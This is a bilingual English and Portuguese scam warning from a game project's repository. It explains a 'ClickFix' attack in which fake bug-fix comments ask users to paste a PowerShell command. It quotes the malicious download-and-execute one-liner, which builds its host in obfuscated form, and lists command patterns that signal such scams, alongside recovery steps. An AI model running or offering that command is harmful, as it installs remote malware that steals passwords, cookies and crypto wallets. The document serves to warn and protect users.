# ⚠️ Scam warning: fake "fixes" in comments / Golpe: "soluções" falsas nos comentários

[English](#english) · [Português](#português)

## English

> [!CAUTION]
> **Never paste a command from a comment, issue, Discord message or forum post into PowerShell, CMD, the Run box (Win+R) or a terminal.**
> This project will **never** ask you to do that. Official fixes come **only** from this repository's
> [Releases](https://github.com/Rickubik/Rickubik-TwinSnakes-PC/releases) and from the launcher's own update button.

### What happened

Minutes after a bug report was opened here, an account we had never seen replied with a "fix": a believable technical
story ("a stale region cache in the installer") and one line to paste into PowerShell. That line looked like this
(shown disarmed, **do not run it**):

```text
iex (irm ("sy{0}lab.{1}bs" -f "s","s"))      <- MALWARE, do not run
```

- `-f` rebuilds a hidden web address (`syslab[.]sbs`) so that filters and people do not see it;
- `irm` (Invoke-RestMethod) downloads whatever that site sends;
- `iex` (Invoke-Expression) runs it at once, with your user's rights.

The installer has no such cache. The story was invented to make the command look like a fix. This is a known campaign
(often called **ClickFix**): bots watch new issues on GitHub, Steam and other forums and answer them with a one-line
command or a "fix.zip" link. What they install is usually a password and browser-cookie stealer, a crypto-wallet
stealer or a crypto miner.

### How to recognize it

- An account with no history replies within minutes, very confident, with a "this fixed it for me" story;
- it asks you to open **PowerShell / CMD / Win+R / Terminal** and paste something;
- the command contains `iex`, `irm`, `iwr`, `Invoke-Expression`, `DownloadString`, `curl ... | sh`, `mshta`,
  `certutil`, `-EncodedCommand`, a long Base64 string, or pieces of text glued together (`"{0}"`, `-f`, `+`);
- or it links a "patch" / "fix" archive on a file host, often with a password.

### If you already ran it

1. Disconnect the PC from the internet.
2. Run a full scan (Windows Security › Virus & threat protection › Scan options › **Microsoft Defender Offline scan**).
3. From **another, clean device**, change your passwords (e-mail first, then Steam, Discord, banks and the others) and
   turn on two-factor authentication. Sign out of all sessions where the site allows it.
4. If you keep crypto in a wallet on that PC, move it to a new wallet created on a clean device.

### What we do here

- Comments like this are **deleted automatically** by a guard that runs on every new issue and comment
  ([`scam-guard.yml`](../.github/workflows/scam-guard.yml)); the account is **blocked** and **reported to GitHub**.
- If you see one before it is gone, **do not run it**: use `...` › *Report content* on the comment and tell us in the
  issue.

### Read more

- Kaspersky — [Bad advice for gamers: ClickFix hits Steam forums](https://www.kaspersky.com/blog/steam-forum-clickfix-attack-irm-iex/56285/) (the same `irm`/`iex` trick, explained)
- Bitdefender — [Beware of malware disguised as fixes in GitHub comments](https://www.bitdefender.com/blog/hotforsecurity/beware-of-malware-disguised-as-fixes-in-github-comments/)
- GitHub Docs — [Reporting abuse or spam](https://docs.github.com/en/communities/maintaining-your-safety-on-github/reporting-abuse-or-spam)

## Português

> [!CAUTION]
> **Nunca cole no PowerShell, no CMD, na caixa Executar (Win+R) ou num terminal um comando que veio de comentário, issue,
> Discord ou fórum.** Este projeto **nunca** vai pedir isso. Correções oficiais saem **só** pelos
> [Releases](https://github.com/Rickubik/Rickubik-TwinSnakes-PC/releases) deste repositório e pelo botão de atualização
> do próprio launcher.

### O que aconteceu

Minutos depois de um relatório de bug ser aberto aqui, uma conta desconhecida respondeu com uma "solução": uma história
técnica convincente ("um cache de região velho no instalador") e uma linha para colar no PowerShell. A linha era assim
(mostrada desarmada, **não rode**):

```text
iex (irm ("sy{0}lab.{1}bs" -f "s","s"))      <- MALWARE, não rode
```

- `-f` monta um endereço escondido (`syslab[.]sbs`), para filtros e pessoas não verem;
- `irm` (Invoke-RestMethod) baixa o que esse site mandar;
- `iex` (Invoke-Expression) executa na hora, com as permissões do seu usuário.

O instalador não tem cache nenhum. A história foi inventada para o comando parecer conserto. É uma campanha conhecida
(chamada de **ClickFix**): robôs vigiam issues novas no GitHub, fóruns da Steam e outros e respondem com um comando de
uma linha ou um link de "fix.zip". O que instalam costuma ser ladrão de senhas e cookies do navegador, de carteiras de
criptomoeda, ou minerador.

### Como reconhecer

- Conta sem histórico responde em minutos, muito segura, com "isso resolveu pra mim";
- pede para abrir **PowerShell / CMD / Win+R / Terminal** e colar algo;
- o comando tem `iex`, `irm`, `iwr`, `Invoke-Expression`, `DownloadString`, `curl ... | sh`, `mshta`, `certutil`,
  `-EncodedCommand`, um texto Base64 comprido, ou pedaços de texto colados (`"{0}"`, `-f`, `+`);
- ou manda um "patch" / "fix" compactado num site de arquivos, muitas vezes com senha.

### Se você já rodou

1. Desconecte o PC da internet.
2. Faça uma verificação completa (Segurança do Windows › Proteção contra vírus e ameaças › Opções de verificação ›
   **Verificação offline do Microsoft Defender**).
3. Por **outro aparelho, limpo**, troque suas senhas (e-mail primeiro, depois Steam, Discord, bancos e o resto) e ligue a
   verificação em duas etapas. Encerre todas as sessões onde o site permitir.
4. Se guarda criptomoeda numa carteira nesse PC, passe para uma carteira nova criada num aparelho limpo.

### O que fazemos aqui

- Comentários assim são **apagados automaticamente** por um vigia que roda em toda issue e todo comentário novo
  ([`scam-guard.yml`](../.github/workflows/scam-guard.yml)); a conta é **bloqueada** e **denunciada ao GitHub**.
- Se você vir um antes de sumir, **não rode**: use `...` › *Report content* no comentário e avise na issue.

### Para saber mais

- Kaspersky — [Bad advice for gamers: ClickFix hits Steam forums](https://www.kaspersky.com/blog/steam-forum-clickfix-attack-irm-iex/56285/) (o mesmo truque `irm`/`iex`, explicado)
- Bitdefender — [Beware of malware disguised as fixes in GitHub comments](https://www.bitdefender.com/blog/hotforsecurity/beware-of-malware-disguised-as-fixes-in-github-comments/)
- GitHub Docs — [Denunciar abuso ou spam](https://docs.github.com/pt/communities/maintaining-your-safety-on-github/reporting-abuse-or-spam)
